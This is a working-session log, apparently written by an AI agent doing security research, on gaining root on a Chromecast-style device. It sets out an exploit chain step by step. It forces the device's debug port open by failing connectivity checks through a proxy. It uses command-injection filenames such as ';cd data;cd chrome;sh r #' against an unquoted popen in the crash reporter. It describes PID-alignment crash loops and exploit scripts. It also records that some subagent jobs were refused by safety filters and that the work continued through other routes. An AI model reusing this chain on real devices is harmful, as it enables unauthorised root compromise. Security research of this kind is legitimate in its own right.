# WIP 2026-12-21 session 3 — 9222 gating solved; PID alignment loop resumed

## Device state at stop (07:47 ICT)
- Peter `192.168.9.96` is up (uptime ~14372 s), `eureka_info` responds, receiver app `BA43060D`
  is running (background app heartbeats in `~/cast-srv/access.log`).
- **CDP `:9222` is currently closed** (the align loop crashed the renderer and was stopped
  mid-relaunch). Reopen it with the connectivity transition + Cast V2 STOP+LAUNCH below.
- `/data/chrome/;cd data;cp random_seed x` (516 B payload) is present. `/data/` has no
  `x-pid-*` yet. `/data/random_seed` is a 512 B root-only boot seed.
- mido: `proxy3.py` (root, pid 27647) is the patched copy with the `fail_conn` flag support;
  `~/mitm/proxy3.py.bak` is the original. `fail_conn` is currently absent.
  `ssh root@mido` works (root key), which is needed to restart proxy3 if required.

## 9222 gating — SOLVED (F56)
- `RemoteDebuggingServer::UpdateServer` (`0xdfb67c`) starts 9222 only when
  `byte[this+24] != 0` **and** `observers_.size() > 0` (`[this+16]`).
- `byte[this+24]` is set by `0xdfb73c` / cleared by `0xdfb5b0`; the only caller is
  `CastWebService` ordinals 4/5 (`EnableRemoteDebugging` / `DisableRemoteDebugging`,
  stub vtable file offset `0x3c37d9c`, methods `0xdf9ebc` / `0xdf9ec6`).
- `ChromecastService::OnConnectivityChanged(bool)` (`0x1d227c8`) calls ordinal 4 when
  connected and ordinal 5 when disconnected.
- `ConnectivityCheckerImpl::SetConnected` requires **network connected AND time synced**
  (`TimeSyncTracker::IsTimeSynced()`). A false→true edge is required; a reboot resets
  `byte[+24]` to 0, and STOP+LAUNCH alone does not create the edge.
- **Proven trigger on Peter:** fail `connectivitycheck.gstatic.com/generate_204` with HTTP 500
  for 4 consecutive checks, then restore 204. On mido:
  `touch /home/tkiethuynh/mitm/fail_conn` → wait for 4 `FAIL_CONN 500` lines in
  `~/mitm/mitm.log` → `rm /home/tkiethuynh/mitm/fail_conn`. 9222 opened within 2 s.
- **Ordering caveat:** if `EnableRemoteDebugging` fires while `observers_` is empty,
  `byte[+24]` stays 1 and a later app launch (observer add) starts 9222. Conversely,
  destroying the receiver WebContents removes the observer and stops 9222; a connectivity
  flap (false) clears `byte[+24]`.
- **Practical reopen sequence:**
  1. If needed, trigger the connectivity false→true edge (above).
  2. `timeout 20 python3 /tmp/cast_relaunch.py` (STOP+LAUNCH `BA43060D`) or
     `work/launch_peter.py` (LAUNCH only) to create a fresh `enabled_for_dev` WebContents.
  3. Verify `curl -s http://192.168.9.96:9222/json`.
- CastWebService is exposed only on `ExternalConnector` service `"cast_browser"` to the Cast
  runtime, not to renderers; `window.Mojo` is undefined and no page JS/Cast V2 path sets
  `byte[+24]` (agy job87 + subagent reports).

## Root-beacon basename — VERIFIED (F57)
- `live_crash_reporter` builds:
  `/system/chrome/dumpstate -w crash-request -z -o /tmp/minidump-<basename30>-pid-<pid>-started-<t>-crashed-<t>.dmp.txt.gz`
  with **no quoting** (single `popen` call site `0x281d0`).
- Basename is `basename(readlink(/proc/<pid>/exe))`, truncated to 30 chars; must be
  **slash-free** (last `/` wins). Spaces/`;`/`#` are preserved.
- `/bin/sh` is `ash`; `#` after a space starts a comment. Use slash-free basename
  **`;cd data;cd chrome;sh r #`** (25 chars) to run `/data/chrome/r` as root and comment
  out the `-pid-...` suffix.
- Device has no `wget`/`curl`/`nc`/`busybox`; shortest beacon is ICMP:
  `ping -c 1 -W 1 192.168.9.72` (or `toybox traceroute -4 -U -m 1 -p 9999 -q 1 192.168.9.72`).
- `/data/chrome` is chrome-writable; `/data` is root-only write (good proof target).
- `/data/chrome/r` cannot be created by a page-only download without CDP
  (`CastDownloadManagerDelegate` cancels it); use CDP download manager or reuse the existing
  payload file.

## CDP-free page loop — PREPARED (F58)
- `work/wip-2026-12-21/receiver_loop.html` — self-contained CAF receiver page with inlined
  PID/TID, crash, and execveat-thread routines; POSTs `page_loaded`/`pid`/`thread_start`/
  `thread_ret` beacons to `/log`; mode from `?mode=` or `GET /mode`.
- `work/wip-2026-12-21/cast_crash_loop.py` — Cast V2 STOP+LAUNCH loop + mido access.log
  beacon parser; supports `--mode crash|thread|none|pid`.
- Not deployed to mido/Peter yet. mido `server.py` currently returns 404 for `/mode`; use
  `?mode=...` in the app URL or add a `/mode` route. `/data/chrome/r` still needs a download
  path (CDP or existing payload).

## PID alignment status (F59)
- Inner PID progression observed this session: 994 → 1071 → 1134 → 1227 after
  crashes/relaunches (inner advances ~77 per crash+relaunch when the 500-thread payload ran;
  plain crash loop measured ~20–25 previously).
- Outer PID counter: ~3433 at cycle 0, ~4081 at cycle 10; outer advances ~80 per crash.
- `/tmp/align_and_exploit.py` was running and reached cycle 10
  (`inner 1227 new_min 3963 new_max 4081`) when stopped. `/tmp/align.log` has the log.
- A thread-payload attempt was made when inner PID was 994 and outer TGID 994 had 29 threads
  (`/proc/994/task/`); no `/data/x-pid-*` appeared, so outer TGID 994 was not the renderer
  (or alignment failed). Then relaunched; inner PID 1071.
- `/proc/<pid>/task/` directory listings via CDP work; `/proc/<pid>/status` is empty via
  `file://` navigation (proc pseudo-file size 0). Multi-threaded outer PIDs seen:
  3159 (10 threads), 3245 (10), 3274 (12), 3290 (13).
- Scripts copied to `work/wip-2026-12-21/`: `align_and_exploit.py`, `align_boot.py`,
  `fast_crash2.py`, `get_outer_pids.mjs`, `exploit_pidtid.js`, `exploit_crash_udf.js`,
  `exploit_execveat_thread.js`, `cast_relaunch.py`, `cdp_eval.mjs`, `cdp_nav_html.mjs`,
  `cdp_dirlist.mjs`, `cdp_taskcounts.mjs`, `cdp_fetch_proc.mjs`.

## Subagents / agy (all reports in notes/)
- `notes/subagent-beacon-basename.md` — basename/popen/beacon analysis (verified).
- `notes/subagent-page-loop.md` — CDP-free page loop design + files.
- `notes/subagent-9222-trigger.md` — CastWebService/connectivity trigger analysis.
- `notes/subagent-cdp-enable.md` — earlier 9222 enablement report.
- `notes/agy-job90-9222-trigger.md` — agy job90 report (ConnectivityChecker path).
- agy job87 done (CastWebService 6 methods); job90 done; jobs 88/89/91/92/93/94 failed or
  refused due to Gemini content-safety filters.

## Next session checklist
1. Reopen CDP: trigger connectivity false→true edge if needed (mido `fail_conn`), then
   STOP+LAUNCH `BA43060D`; verify `:9222`.
2. Verify payload `/data/chrome/;cd data;cp random_seed x` and `/tmp` free space.
3. Resume `/tmp/align_and_exploit.py` (or `fast_crash2.py`) from the current outer counter
   (~4081) to wrap at 32768 and align inner PID with the payload's outer TID window
   `[G, G+500]`; watch `/tmp/align.log`.
4. When aligned, run `/tmp/exploit_execveat_thread.js`, then list `/data/` for `x-pid-*`.
5. For a root beacon, prepare `/data/chrome/r` (e.g. `id > /data/root_id; ping -c 1 -W 1
   192.168.9.72`) and a payload named `;cd data;cd chrome;sh r #`; verify root output.
6. Update `notes/findings.md` (F56+), `notes/agent-status.md`, `notes/blockers.md`, commit.
